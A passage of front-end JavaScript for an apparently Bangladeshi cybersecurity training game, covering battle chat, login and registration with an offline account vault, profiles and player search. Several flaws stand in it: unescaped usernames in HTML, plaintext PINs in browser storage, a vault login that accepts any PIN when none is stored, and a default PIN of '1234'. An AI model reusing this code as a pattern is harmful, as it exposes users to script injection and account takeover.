    container.innerHTML = `<div class="text-slate-500 text-center py-2 text-[11px]">Chat channel active. Send a tactical taunt or message to your opponent!</div>`;
    return;
  }

  container.innerHTML = messages.map(m => {
    const isMe = m.sender.toLowerCase() === state.account.username.toLowerCase();
    const genderTag = m.gender === 'female' ? '<span class="text-pink-400">♀️</span>' : '<span class="text-cyan-400">♂️</span>';
    return `
      <div class="flex items-start gap-2 ${isMe ? 'flex-row-reverse text-right' : 'text-left'}">
        <div class="w-6 h-6 rounded-full overflow-hidden flex-shrink-0 bg-slate-800 border border-slate-700 flex items-center justify-center text-xs">
          ${renderAvatarHTML(m.avatar, "w-full h-full")}
        </div>
        <div class="max-w-[78%]">
          <div class="text-[9px] text-slate-500 space-x-1">
            <span class="font-bold ${isMe ? 'text-cyan-300' : 'text-slate-300'}">${m.sender}</span>
            <span>${genderTag}</span>
          </div>
          <div class="inline-block p-2 rounded-xl text-xs ${isMe ? 'bg-cyan-500/20 border border-cyan-500/30 text-cyan-200' : 'bg-slate-900 border border-slate-800 text-slate-200'}">
            ${escapeHtml(m.text)}
          </div>
        </div>
      </div>
    `;
  }).join('');

  if (messages.length !== lastChatMsgCount) {
    lastChatMsgCount = messages.length;
    container.scrollTop = container.scrollHeight;
  }
}

function escapeHtml(text) {
  return String(text)
    .replace(/&/g, "&amp;")
    .replace(/</g, "&lt;")
    .replace(/>/g, "&gt;")
    .replace(/"/g, "&quot;")
    .replace(/'/g, "&#039;");
}

async function sendQuickTaunt(tauntText) {
  if (!state.battle.activeRoom) return;
  sounds.click();
  haptic('light');

  try {
    const res = await fetch(API_BASE + '/api/cyber/battle/send-chat', {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({
        roomId: state.battle.activeRoom.id,
        username: state.account.username,
        text: tauntText,
        type: 'taunt'
      })
    });
    const data = await res.json();
    if (data.success && data.room) {
      state.battle.activeRoom = data.room;
      renderBattleChatMessages(data.room.chatMessages || []);
    }
  } catch (e) {}
}

async function handleSendBattleChat(e) {
  e.preventDefault();
  if (!state.battle.activeRoom) return;

  const input = document.getElementById('combatChatInput');
  const text = input.value.trim();
  if (!text) return;

  sounds.click();
  input.value = '';

  try {
    const res = await fetch(API_BASE + '/api/cyber/battle/send-chat', {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({
        roomId: state.battle.activeRoom.id,
        username: state.account.username,
        text,
        type: 'chat'
      })
    });
    const data = await res.json();
    if (data.success && data.room) {
      state.battle.activeRoom = data.room;
      renderBattleChatMessages(data.room.chatMessages || []);
    }
  } catch (e) {}
}

function startRoundTimer() {
  clearInterval(state.battle.roundTimer);
  state.battle.timeLeft = 12;
  const timerBox = document.getElementById('combatTimerBox');

  state.battle.roundTimer = setInterval(() => {
    state.battle.timeLeft--;
    if (timerBox) timerBox.textContent = state.battle.timeLeft;

    if (state.battle.timeLeft <= 0) {
      clearInterval(state.battle.roundTimer);
      // Auto-submit timeout move if not answered
      if (state.battle.activeRoom && state.battle.activeRoom.status === 'BATTLING') {
        submitCombatMove(state.battle.activeRoom.currentRoundIdx, -1);
      }
    }
  }, 1000);
}

async function submitCombatMove(roundIdx, answerIdx) {
  sounds.laserShoot();
  haptic('hit');
  triggerLaserShot();

  try {
    const res = await fetch(API_BASE + '/api/cyber/battle/submit-move', {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({
        roomId: state.battle.activeRoom.id,
        username: state.account.username,
        roundIdx,
        answerIdx
      })
    });

    const data = await res.json();
    if (data.success && data.room) {
      state.battle.activeRoom = data.room;
      renderBattleUI(data.room);
      startRoundTimer();

      if (data.room.status === 'FINISHED') {
        clearInterval(state.battle.pollTimer);
        clearInterval(state.battle.roundTimer);
        setTimeout(() => showBattleVictory(data.room), 700);
      }
    }
  } catch (err) {
    console.error('Submit move error:', err);
  }
}

function triggerLaserShot() {
  const overlay = document.getElementById('laserOverlay');
  if (!overlay) return;
  const laser = document.createElement('div');
  laser.className = 'laser-strike';
  laser.style.top = '40%';
  laser.style.left = '10%';
  laser.style.width = '80%';
  overlay.appendChild(laser);
  setTimeout(() => laser.remove(), 550);
}

function showBattleVictory(room) {
  const isWinner = room.winner.toLowerCase() === state.account.username.toLowerCase();
  const isDraw = room.winner === 'DRAW';

  if (isWinner) {
    sounds.victory();
    haptic('win');
    triggerConfetti();
    document.getElementById('victoryIcon').textContent = '🏆';
    document.getElementById('victoryTitle').textContent = 'VICTORY ACHIEVED!';
    document.getElementById('victorySubtitle').textContent = 'Opponent firewall neutralized. Competitive rating increased!';
    document.getElementById('victoryTrophies').textContent = '+30 🏆';
    document.getElementById('victoryXP').textContent = '+100 ⚡';
  } else if (isDraw) {
    document.getElementById('victoryIcon').textContent = '⚖️';
    document.getElementById('victoryTitle').textContent = 'TACTICAL DRAW';
    document.getElementById('victorySubtitle').textContent = 'Mutual counter-measures balanced. No rating change.';
    document.getElementById('victoryTrophies').textContent = '+0 🏆';
    document.getElementById('victoryXP').textContent = '+25 ⚡';
  } else {
    sounds.wrong();
    haptic('hit');
    document.getElementById('victoryIcon').textContent = '💥';
    document.getElementById('victoryTitle').textContent = 'FIREWALL BREACHED';
    document.getElementById('victorySubtitle').textContent = `Victor: ${room.winner}. Analyze logs and adapt your defense.`;
    document.getElementById('victoryTrophies').textContent = '-15 🏆';
    document.getElementById('victoryXP').textContent = '+10 ⚡';
  }

  // Refresh user account after match result
  checkAndFetchServerProfile();

  document.getElementById('battleCombatScreen').classList.add('hidden');
  document.getElementById('battleVictoryModal').classList.remove('hidden');
}

function returnToArenaLobby() {
  clearInterval(state.battle.pollTimer);
  clearInterval(state.battle.roundTimer);
  document.getElementById('battleVictoryModal').classList.add('hidden');
  document.getElementById('battleCombatScreen').classList.add('hidden');
  document.getElementById('battleArenaLobby').classList.remove('hidden');
}

// ============ USER ACCOUNT & AUTHENTICATION ============
function openAuthModal() {
  sounds.click();
  document.getElementById('authModal').classList.remove('hidden');
}

function closeAuthModal() {
  document.getElementById('authModal').classList.add('hidden');
}

function continueAsGuest() {
  sounds.click();
  closeAuthModal();
}

// ============ LOCAL ACCOUNT VAULT (OFFLINE & RECOVERY REDUNDANCY) ============
function getLocalAccountVault() {
  try {
    const raw = localStorage.getItem('cybergames_vault_accounts');
    return raw ? JSON.parse(raw) : {};
  } catch (e) {
    return {};
  }
}

function saveAccountToLocalVault(profile, pin = '') {
  if (!profile || !profile.username || profile.username.startsWith('Guest_')) return;
  try {
    const vault = getLocalAccountVault();
    const key = profile.username.toLowerCase();
    const existing = vault[key] || {};
    vault[key] = {
      username: profile.username,
      pin: pin || existing.pin || '',
      profile: {
        ...(existing.profile || {}),
        ...profile
      },
      lastUsed: new Date().toISOString()
    };
    localStorage.setItem('cybergames_vault_accounts', JSON.stringify(vault));
  } catch (e) {}
}

function fillSavedVaultAccount(username, pin) {
  sounds.click();
  const uInput = document.getElementById('loginUsernameInput');
  const pInput = document.getElementById('loginPinInput');
  if (uInput) uInput.value = username;
  if (pInput) {
    if (pin) pInput.value = pin;
    pInput.focus();
  }
}

function renderVaultAccountsList() {
  const container = document.getElementById('savedVaultAccountsContainer');
  const list = document.getElementById('savedVaultAccountsList');
  if (!container || !list) return;

  const vault = getLocalAccountVault();
  const keys = Object.keys(vault);
  if (keys.length === 0) {
    container.classList.add('hidden');
    return;
  }

  container.classList.remove('hidden');
  list.innerHTML = keys.map(k => {
    const item = vault[k];
    const u = item.username || k;
    const av = (item.profile && item.profile.avatar) || '👨‍💻';
    const pin = item.pin || '';
    return `
      <button type="button" onclick="fillSavedVaultAccount('${escapeHtml(u)}', '${escapeHtml(pin)}')" class="px-2.5 py-1 rounded-lg bg-slate-900 hover:bg-cyan-500/20 border border-slate-700 hover:border-cyan-400 text-cyan-300 flex items-center gap-1.5 transition-all text-xs font-mono-cyber shadow-sm">
        <span>${typeof av === 'string' && av.length <= 4 ? av : '👤'}</span>
        <span class="font-bold">${escapeHtml(u)}</span>
      </button>
    `;
  }).join('');
}

function switchAuthTab(tab) {
  sounds.click();
  state.authTab = tab;
  const isReg = tab === 'register';
  const isRecover = tab === 'recover';

  const regBtn = document.getElementById('authTabRegisterBtn');
  const logBtn = document.getElementById('authTabLoginBtn');
  const recBtn = document.getElementById('authTabRecoverBtn');

  if (regBtn) {
    regBtn.className = isReg
      ? 'py-2 rounded-lg bg-cyan-500 text-slate-950 font-bold transition-all flex items-center justify-center gap-1 text-[11px]'
      : 'py-2 rounded-lg text-slate-400 hover:text-white transition-all flex items-center justify-center gap-1 text-[11px]';
  }
  if (logBtn) {
    logBtn.className = (!isReg && !isRecover)
      ? 'py-2 rounded-lg bg-cyan-500 text-slate-950 font-bold transition-all flex items-center justify-center gap-1 text-[11px]'
      : 'py-2 rounded-lg text-slate-400 hover:text-white transition-all flex items-center justify-center gap-1 text-[11px]';
  }
  if (recBtn) {
    recBtn.className = isRecover
      ? 'py-2 rounded-lg bg-amber-500 text-slate-950 font-bold transition-all flex items-center justify-center gap-1 text-[11px]'
      : 'py-2 rounded-lg text-slate-400 hover:text-white transition-all flex items-center justify-center gap-1 text-[11px]';
  }

  const regForm = document.getElementById('regForm');
  const logForm = document.getElementById('loginForm');
  const recForm = document.getElementById('recoverForm');

  if (regForm) regForm.classList.toggle('hidden', !isReg);
  if (logForm) logForm.classList.toggle('hidden', isReg || isRecover);
  if (recForm) recForm.classList.toggle('hidden', !isRecover);

  if (!isReg && !isRecover) {
    renderVaultAccountsList();
  }
}

// Log Out Handler
function handleLogOut() {
  sounds.click();
  const confirmOut = confirm('আপনি কি নিশ্চিত যে আপনি অ্যাকাউন্ট থেকে লগআউট করতে চান?');
  if (!confirmOut) return;

  const currentU = state.account.username;
  const guestName = 'Guest_' + Math.floor(1000 + Math.random() * 9000);

  state.account = {
    username: guestName,
    gender: 'male',
    avatar: '🔰',
    division: 'Dhaka',
    institution: 'Cyber Sentinel Academy',
    level: 1,
    level4Completed: false,
    completedMissions: [],
    xp: 0,
    trophies: 100,
    rank: 'Script Kiddie',
    battles: { total: 0, wins: 0, losses: 0, winStreak: 0, matchHistory: [] },
    streak: { current: 1, highest: 1, lastClaimDate: null, totalClaims: 1 }
  };

  localStorage.removeItem('cyber_user');
  localStorage.removeItem('cyber_gender');
  localStorage.removeItem('cyber_avatar');
  localStorage.removeItem('cyber_division');
  localStorage.removeItem('cyber_institution');
  localStorage.removeItem('cyber_l4_done');
  localStorage.removeItem('cyber_missions');
  localStorage.removeItem('cyber_xp');
  localStorage.removeItem('cyber_trophies');

  syncLocalProfileHUD();
  renderProfileStats();
  checkCombatGate();

  const hudLogoutBtn = document.getElementById('hudLogoutBtn');
  if (hudLogoutBtn) hudLogoutBtn.classList.add('hidden');

  alert(`👋 সফলভাবে লগআউট সম্পন্ন হয়েছে। Operative ${currentU} এর সেশন সমাপ্ত।`);
  switchMainTab('training');
}

function selectAuthGender(gender) {
  sounds.click();
  state.authSelectedGender = gender;
  const isMale = gender === 'male';

  const maleBtn = document.getElementById('genderMaleBtn');
  const femaleBtn = document.getElementById('genderFemaleBtn');

  if (isMale) {
    maleBtn.className = 'p-2.5 rounded-xl border-2 border-cyan-400 bg-cyan-500/20 text-cyan-300 font-bold flex items-center justify-center gap-2';
    femaleBtn.className = 'p-2.5 rounded-xl border border-slate-700 bg-slate-900 text-slate-400 font-bold flex items-center justify-center gap-2';
    if (!state.authUploadedPhoto) {
      document.getElementById('authPhotoPreviewIcon').textContent = '👨‍💻';
    }
  } else {
    maleBtn.className = 'p-2.5 rounded-xl border border-slate-700 bg-slate-900 text-slate-400 font-bold flex items-center justify-center gap-2';
    femaleBtn.className = 'p-2.5 rounded-xl border-2 border-pink-400 bg-pink-500/20 text-pink-300 font-bold flex items-center justify-center gap-2';
    if (!state.authUploadedPhoto) {
      document.getElementById('authPhotoPreviewIcon').textContent = '👩‍💻';
    }
  }
}

async function handleAuthPhotoUploaded(file) {
  if (!file) return;
  sounds.click();
  try {
    const dataUrl = await compressImage(file, 128);
    state.authUploadedPhoto = dataUrl;
    const box = document.getElementById('authPhotoPreviewBox');
    box.innerHTML = `<img src="${dataUrl}" class="w-full h-full object-cover rounded-full" alt="Profile Preview">`;
    document.getElementById('authPhotoName').textContent = file.name || 'Photo selected';
  } catch (err) {
    alert(err.message || 'Failed to process image.');
  }
}

let selectedPresetAvatar = '👨‍💻';
function initAvatarPickers() {
  const avatars = ['👨‍💻', '👩‍💻', '🔰', '🕵️‍♂️', '⚡', '🛡️', '🦅', '💀', '🧬', '🚀'];
  const container = document.getElementById('authAvatarPicker');
  if (!container) return;
  container.innerHTML = avatars.map((av, i) => `
    <button type="button" onclick="chooseAuthAvatar('${av}', this)" class="avatar-cell p-2 rounded-lg border border-slate-700 bg-slate-800 text-center hover:border-cyan-400 transition-all ${i === 0 ? 'border-cyan-400 bg-cyan-500/20' : ''}">
      ${av}
    </button>
  `).join('');
}

function chooseAuthAvatar(av, btn) {
  selectedPresetAvatar = av;
  state.authUploadedPhoto = null;
  document.getElementById('authPhotoPreviewBox').innerHTML = `<span id="authPhotoPreviewIcon" class="text-2xl">${av}</span>`;
  document.getElementById('authPhotoName').textContent = 'Preset avatar selected';
  document.querySelectorAll('.avatar-cell').forEach(b => b.classList.remove('border-cyan-400', 'bg-cyan-500/20'));
  btn.classList.add('border-cyan-400', 'bg-cyan-500/20');
}

// Register Submission with Vault Persistence Redundancy
async function handleRegisterSubmit(e) {
  e.preventDefault();
  sounds.click();
  const username = document.getElementById('regUsernameInput').value.trim();
  const pin = document.getElementById('regPinInput').value.trim();
  const division = document.getElementById('regDivisionSelect').value;
  const institution = document.getElementById('regInstitutionSelect') ? document.getElementById('regInstitutionSelect').value : 'Cyber Sentinel Academy';
  const avatar = state.authUploadedPhoto || selectedPresetAvatar;
  const gender = state.authSelectedGender;
  const securityQuestion = document.getElementById('regSecQuestionSelect') ? document.getElementById('regSecQuestionSelect').value : '';
  const securityAnswer = document.getElementById('regSecAnswerInput') ? document.getElementById('regSecAnswerInput').value.trim() : '';

  // Local vault profile backup
  const recoveryKey = `KEY-${Math.random().toString(36).substring(2, 6).toUpperCase()}-${Math.floor(1000 + Math.random() * 9000)}`;
  const localProfile = {
    username,
    gender,
    avatar,
    division,
    institution,
    level: 1,
    level4Completed: false,
    completedMissions: [],
    xp: 0,
    trophies: 100,
    rank: 'Script Kiddie',
    recoveryKey,
    securityQuestion,
    streak: { current: 1, highest: 1, lastClaimDate: new Date().toISOString().split('T')[0], totalClaims: 1 },
    battles: { total: 0, wins: 0, losses: 0, winStreak: 0, highestTrophies: 100, matchHistory: [] },
    badges: ['recruit_2026'],
    createdAt: new Date().toISOString()
  };
  saveAccountToLocalVault(localProfile, pin);

  try {
    const res = await fetch(API_BASE + '/api/cyber/auth/register', {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({
        username,
        pin,
        division,
        institution,
        avatar,
        gender,
        securityQuestion,
        securityAnswer
      })
    });

    const data = await res.json();
    if (data.success && data.profile) {
      saveAccountToLocalVault(data.profile, pin);
      applySignedInProfile(data.profile);
      if (data.profile.recoveryKey) {
        showRecoveryKeyModal(data.profile.recoveryKey);
      } else {
        alert(`🎉 স্বাগতম Operative ${data.profile.username}! আপনার অ্যাকাউন্ট সফলভাবে তৈরি ও সেভ হয়েছে।`);
      }
    } else {
      alert(data.error || 'রেজিস্ট্রেশন ব্যর্থ হয়েছে।');
    }
  } catch (err) {
    // Graceful offline fallback: Activate local vault account immediately
    applySignedInProfile(localProfile);
    showRecoveryKeyModal(localProfile.recoveryKey);
    // Background retry restore
    setTimeout(() => {
      fetch(API_BASE + '/api/cyber/vault/restore', {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ ...localProfile, pin })
      }).catch(() => {});
    }, 3000);
  }
}

// Login Submission with Self-Healing Vault Redundancy
async function handleLoginSubmit(e) {
  e.preventDefault();
  sounds.click();
  const username = document.getElementById('loginUsernameInput').value.trim();
  const pin = document.getElementById('loginPinInput').value.trim();

  const vault = getLocalAccountVault();
  const vaultItem = vault[username.toLowerCase()];

  try {
    const res = await fetch(API_BASE + '/api/cyber/auth/login', {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({
        username,
        pin,
        vaultBackup: vaultItem ? vaultItem.profile : null
      })
    });

    const data = await res.json();
    if (data.success && data.profile) {
      saveAccountToLocalVault(data.profile, pin);
      applySignedInProfile(data.profile);
      alert(`🔑 স্বাগতম, Operative ${data.profile.username}!`);
      return;
    } else if (data.error && data.error.includes('PIN')) {
      alert(data.error);
      return;
    }
  } catch (err) {
    // Network timeout or cold start on server
  }

  // Vault fallback authentication:
  if (vaultItem) {
    if (!vaultItem.pin || vaultItem.pin === pin) {
      applySignedInProfile(vaultItem.profile);
      alert(`🔑 স্বাগতম Operative ${vaultItem.profile.username}! সংরক্ষিত ভল্ট থেকে সফলভাবে লগইন হয়েছে।`);
      // Background restoration to server
      fetch(API_BASE + '/api/cyber/vault/restore', {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ ...(vaultItem.profile || {}), pin })
      }).catch(() => {});
      return;
    } else {
      alert('ভুল পিন বা পাসওয়ার্ড দেওয়া হয়েছে। পুনরায় চেষ্টা করুন।');
      return;
    }
  }

  alert('লগইন ব্যর্থ হয়েছে। ইউজারনেম খুঁজে পাওয়া যায়নি অথবা সার্ভার কানেকশন নেই।');
}

function applySignedInProfile(profile) {
  state.account = {
    ...state.account,
    username: profile.username,
    gender: profile.gender || 'male',
    avatar: profile.avatar || '👨‍💻',
    division: profile.division || 'Dhaka',
    institution: profile.institution || 'Cyber Sentinel Academy',
    level4Completed: !!profile.level4Completed,
    completedMissions: profile.completedMissions || [],
    streak: profile.streak || { current: 1, highest: 1, lastClaimDate: null, totalClaims: 1 },
    xp: profile.xp || 0,
    trophies: profile.trophies || 100,
    rank: profile.rank || 'Script Kiddie',
    badges: profile.badges || ['recruit_2026'],
    lastDailyChallengeDate: profile.lastDailyChallengeDate || null,
    battles: profile.battles || { total: 0, wins: 0, losses: 0 }
  };

  saveLocalAccount();
  syncLocalProfileHUD();
  closeAuthModal();
  checkCombatGate();
  initDailyThreatChallenge();
  renderProfileStats();

  sounds.correct();
  triggerConfetti();
}

// Profile Photo Update inside Profile Tab
function triggerProfilePhotoPicker() {
  sounds.click();
  const input = document.getElementById('profilePhotoPickerInput');
  if (input) input.click();
}

async function handleProfilePhotoSelected(file) {
  if (!file) return;
  sounds.click();
  try {
    const dataUrl = await compressImage(file, 128);
    state.account.avatar = dataUrl;
    saveLocalAccount();
    syncLocalProfileHUD();
    renderProfileStats();

    // Sync to server if registered account
    if (state.account.username && !state.account.username.startsWith('Guest_')) {
      await fetch(API_BASE + '/api/cyber/profile/update-avatar', {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({
          username: state.account.username,
          avatar: dataUrl
        })
      });
    }

    sounds.correct();
    alert('📸 Profile photo successfully updated!');
  } catch (err) {
    alert(err.message || 'Failed to update profile photo.');
  }
}

async function toggleUserGender() {
  sounds.click();
  const newGender = state.account.gender === 'male' ? 'female' : 'male';
  state.account.gender = newGender;
  saveLocalAccount();
  syncLocalProfileHUD();
  renderProfileStats();

  if (state.account.username && !state.account.username.startsWith('Guest_')) {
    try {
      await fetch(API_BASE + '/api/cyber/profile/update-gender', {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({
          username: state.account.username,
          gender: newGender
        })
      });
    } catch (e) {}
  }
}

async function checkAndFetchServerProfile() {
  if (!state.account.username || state.account.username.startsWith('Guest_')) return;
  try {
    const res = await fetch(API_BASE + `/api/cyber/profile/${encodeURIComponent(state.account.username)}`);
    if (res.ok) {
      const data = await res.json();
      if (data.success && data.profile) {
        state.account.avatar = data.profile.avatar || state.account.avatar;
        state.account.gender = data.profile.gender || state.account.gender;
        state.account.division = data.profile.division || state.account.division;
        state.account.institution = data.profile.institution || state.account.institution || 'Cyber Sentinel Academy';
        state.account.streak = data.profile.streak || state.account.streak;
        state.account.xp = Math.max(state.account.xp, data.profile.xp || 0);
        state.account.trophies = Math.max(state.account.trophies, data.profile.trophies || 100);
        state.account.level4Completed = data.profile.level4Completed;
        state.account.rank = data.profile.rank;
        state.account.battles = data.profile.battles;
        if (Array.isArray(data.profile.badges)) state.account.badges = data.profile.badges;
        saveLocalAccount();
        saveAccountToLocalVault(state.account);
        syncLocalProfileHUD();
        checkCombatGate();
      }
    } else if (res.status === 404) {
      // Self-healing: Render container wiped ephemeral memory. Resurrect from local vault!
      const vault = getLocalAccountVault();
      const item = vault[state.account.username.toLowerCase()];
      if (item && item.profile) {
        await fetch(API_BASE + '/api/cyber/vault/restore', {
          method: 'POST',
          headers: { 'Content-Type': 'application/json' },
          body: JSON.stringify({ ...item.profile, pin: item.pin || '1234' })
        });
      }
    }
  } catch (e) {}
}

function saveLocalAccount() {
  localStorage.setItem('cyber_user', state.account.username);
  localStorage.setItem('cyber_gender', state.account.gender);
  localStorage.setItem('cyber_avatar', state.account.avatar);
  localStorage.setItem('cyber_division', state.account.division);
  if (state.account.institution) localStorage.setItem('cyber_institution', state.account.institution);
  if (state.account.streak) localStorage.setItem('cyber_streak', JSON.stringify(state.account.streak));
  localStorage.setItem('cyber_l4_done', state.account.level4Completed ? 'true' : 'false');
  localStorage.setItem('cyber_missions', JSON.stringify(state.account.completedMissions));
  localStorage.setItem('cyber_xp', state.account.xp);
  localStorage.setItem('cyber_trophies', state.account.trophies);
  if (state.account.badges) localStorage.setItem('cyber_badges', JSON.stringify(state.account.badges));
  if (state.account.lastDailyChallengeDate) localStorage.setItem('cyber_daily_date', state.account.lastDailyChallengeDate);
}

function syncLocalProfileHUD() {
  const hudAvatar = document.getElementById('hudAvatar');
  if (hudAvatar) hudAvatar.innerHTML = renderAvatarHTML(state.account.avatar, "w-full h-full");

  const hudUser = document.getElementById('hudUsername');
  if (hudUser) hudUser.textContent = state.account.username;

  const hudGender = document.getElementById('hudGenderBadge');
  if (hudGender) {
    hudGender.innerHTML = state.account.gender === 'female' ? '♀️' : '♂️';
    hudGender.className = state.account.gender === 'female'
      ? 'text-[9px] font-bold px-1.5 py-0.2 rounded-full bg-pink-500/20 text-pink-300 border border-pink-500/40'
      : 'text-[9px] font-bold px-1.5 py-0.2 rounded-full bg-cyan-500/20 text-cyan-300 border border-cyan-500/40';
  }

  const hudStreak = document.getElementById('hudStreakCount');
  if (hudStreak) {
    hudStreak.textContent = state.account.streak ? (state.account.streak.current || 1) : 1;
  }

  const hudTro = document.getElementById('hudTrophies');
  if (hudTro) hudTro.textContent = state.account.trophies;

  const hudXp = document.getElementById('hudXP');
  if (hudXp) hudXp.textContent = state.account.xp.toLocaleString();

  const hudLic = document.getElementById('hudLicenseBadge');
  if (hudLic) {
    hudLic.textContent = state.account.level4Completed ? 'LICENSED' : 'LVL 1';
    hudLic.className = state.account.level4Completed
      ? 'text-[8px] font-orbitron px-1 py-0.2 rounded bg-emerald-500/20 text-emerald-300 font-bold'
      : 'text-[8px] font-orbitron px-1 py-0.2 rounded bg-amber-500/20 text-amber-300 font-bold';
  }

  const hudLogoutBtn = document.getElementById('hudLogoutBtn');
  if (hudLogoutBtn) {
    const isGuest = !state.account.username || state.account.username.startsWith('Guest_');
    hudLogoutBtn.classList.toggle('hidden', isGuest);
  }
}

function renderProfileStats() {
  const profAvatar = document.getElementById('profAvatar');
  if (profAvatar) profAvatar.innerHTML = renderAvatarHTML(state.account.avatar, "w-full h-full");

  const profUser = document.getElementById('profUsername');
  if (profUser) profUser.textContent = state.account.username;

  const profGenderBadge = document.getElementById('profGenderBadge');
  if (profGenderBadge) {
    profGenderBadge.innerHTML = state.account.gender === 'female' ? '♀️ Female' : '♂️ Male';
    profGenderBadge.className = state.account.gender === 'female'
      ? 'text-xs font-mono-cyber bg-pink-500/20 text-pink-300 border border-pink-500/40 px-2 py-0.5 rounded-full font-bold'
      : 'text-xs font-mono-cyber bg-cyan-500/20 text-cyan-300 border border-cyan-500/40 px-2 py-0.5 rounded-full font-bold';
  }

  const toggleBtnText = document.getElementById('profGenderToggleBtnText');
  if (toggleBtnText) {
    toggleBtnText.textContent = state.account.gender === 'female' ? 'Switch to Male ♂️' : 'Switch to Female ♀️';
  }

  document.getElementById('profRank').textContent = state.account.rank;
  document.getElementById('profDivision').textContent = `Division: ${state.account.division} • Bangladesh`;
  const profInst = document.getElementById('profInstitution');
  if (profInst) profInst.textContent = `🏛️ ${state.account.institution || 'Cyber Sentinel Academy'}`;
  const profStreak = document.getElementById('profStreak');
  if (profStreak) profStreak.textContent = state.account.streak ? (state.account.streak.current || 1) : 1;
  document.getElementById('profTrophies').textContent = state.account.trophies;
  document.getElementById('profXP').textContent = state.account.xp.toLocaleString();

  const b = state.account.battles || { total: 0, wins: 0, losses: 0 };
  document.getElementById('profWins').textContent = b.wins || 0;
  document.getElementById('profLosses').textContent = b.losses || 0;
  const rate = b.total > 0 ? Math.round((b.wins / b.total) * 100) : 0;
  document.getElementById('profWinRate').textContent = `${rate}%`;
  document.getElementById('profMissions').textContent = `${state.account.completedMissions.length} / 20`;

  renderProfileBadges();

  // Render recent matches
  const matchHist = b.matchHistory || [];
  const histContainer = document.getElementById('profMatchHistory');
  if (matchHist.length === 0) {
    histContainer.innerHTML = `<div class="text-slate-500 text-center py-4">No 1v1 battles fought yet. Enter the Arena to battle!</div>`;
  } else {
    histContainer.innerHTML = matchHist.map(m => `
      <div class="flex items-center justify-between p-2.5 rounded-lg ${m.outcome === 'WIN' ? 'bg-emerald-500/10 border border-emerald-500/30' : 'bg-rose-500/10 border border-rose-500/30'}">
        <span class="font-bold ${m.outcome === 'WIN' ? 'text-emerald-400' : 'text-rose-400'}">${m.outcome}</span>
        <span class="text-slate-300">vs ${m.opponent}</span>
        <span class="font-bold ${m.trophiesChanged > 0 ? 'text-amber-400' : 'text-slate-400'}">${m.trophiesChanged > 0 ? '+' : ''}${m.trophiesChanged} 🏆</span>
      </div>
    `).join('');
  }
}

// ============ REAL-TIME PLAYER SEARCH & DOSSIER ============
let searchTimer = null;
function handlePlayerSearch(val) {
  clearTimeout(searchTimer);
  const dropdown = document.getElementById('searchResultsDropdown');
  if (!val || val.trim().length < 2) {
    dropdown.classList.add('hidden');
    return;
  }

  searchTimer = setTimeout(async () => {
    try {
      const res = await fetch(API_BASE + `/api/cyber/search?q=${encodeURIComponent(val.trim())}`);
      if (!res.ok) return;
      const data = await res.json();
      if (data.success && data.results) {
        if (data.results.length === 0) {
          dropdown.innerHTML = `<div class="text-slate-500 text-center py-2">No operative found</div>`;
        } else {
          dropdown.innerHTML = data.results.map(p => `
            <div onclick="openDossierModal('${p.username}')" class="flex items-center justify-between p-2 rounded-lg hover:bg-slate-900 cursor-pointer transition-all">
              <div class="flex items-center gap-2">
                <div class="w-6 h-6 rounded-full overflow-hidden flex items-center justify-center bg-slate-800">
                  ${renderAvatarHTML(p.avatar, "w-full h-full")}
                </div>
                <span class="font-bold text-white">${p.username}</span>
                ${renderGenderBadge(p.gender)}
                <span class="text-[10px] text-slate-500">(${p.division})</span>
              </div>
              <span class="text-amber-400 font-bold">${p.trophies} 🏆</span>
            </div>
          `).join('');
        }
        dropdown.classList.remove('hidden');
      }
    } catch (e) {}
  }, 250);
}

// Close search dropdown on click outside
document.addEventListener('click', (e) => {
  const dropdown = document.getElementById('searchResultsDropdown');
  if (dropdown && !e.target.closest('#playerSearchInput')) {
    dropdown.classList.add('hidden');
  }
});

let dossierCurrentPlayer = null;
async function openDossierModal(username) {
  sounds.click();
  try {
    const res = await fetch(API_BASE + `/api/cyber/profile/${encodeURIComponent(username)}`);
    if (!res.ok) return;
    const data = await res.json();
    if (data.success && data.profile) {
      const p = data.profile;
      dossierCurrentPlayer = p;
      document.getElementById('dossierAvatar').innerHTML = renderAvatarHTML(p.avatar, "w-full h-full");
      document.getElementById('dossierUsername').textContent = p.username;
      const genEl = document.getElementById('dossierGenderBadge');
      if (genEl) genEl.innerHTML = p.gender === 'female' ? '♀️ Female' : '♂️ Male';
      document.getElementById('dossierRank').textContent = p.rank;
      document.getElementById('dossierDivision').textContent = `Division: ${p.division} • Bangladesh`;
      document.getElementById('dossierTrophies').textContent = `${p.trophies} 🏆`;

      const b = p.battles || { total: 0, wins: 0 };
      const winRate = b.total > 0 ? Math.round((b.wins / b.total) * 100) : 0;
      document.getElementById('dossierWinRate').textContent = `${winRate}%`;

      document.getElementById('dossierModal').classList.remove('hidden');
    }
  } catch (e) {}
}

function closeDossierModal() {
  document.getElementById('dossierModal').classList.add('hidden');
}

function challengeDossierPlayer() {
  if (!dossierCurrentPlayer) return;
  sounds.click();
  closeDossierModal();
  switchMainTab('battle');
  startQuickMatch();
}

// ============ LEADERBOARDS ============
function toggleLeaderboardType(type) {
  sounds.click();
  state.leaderboardType = type;

  const btnTrophy = document.getElementById('lbTrophyBtn');
  const btnXp = document.getElementById('lbXPBtn');
  const btnUniv = document.getElementById('lbUnivBtn');
  const btnDiv = document.getElementById('lbDivBtn');

  if (btnTrophy) btnTrophy.className = type === 'trophies' ? 'px-3 py-1.5 rounded-lg bg-amber-500 text-slate-950 font-bold' : 'px-3 py-1.5 rounded-lg text-slate-400 hover:text-white';
  if (btnXp) btnXp.className = type === 'xp' ? 'px-3 py-1.5 rounded-lg bg-cyan-500 text-slate-950 font-bold' : 'px-3 py-1.5 rounded-lg text-slate-400 hover:text-white';
  if (btnUniv) btnUniv.className = type === 'universities' ? 'px-3 py-1.5 rounded-lg bg-emerald-500 text-slate-950 font-bold' : 'px-3 py-1.5 rounded-lg text-slate-400 hover:text-white';
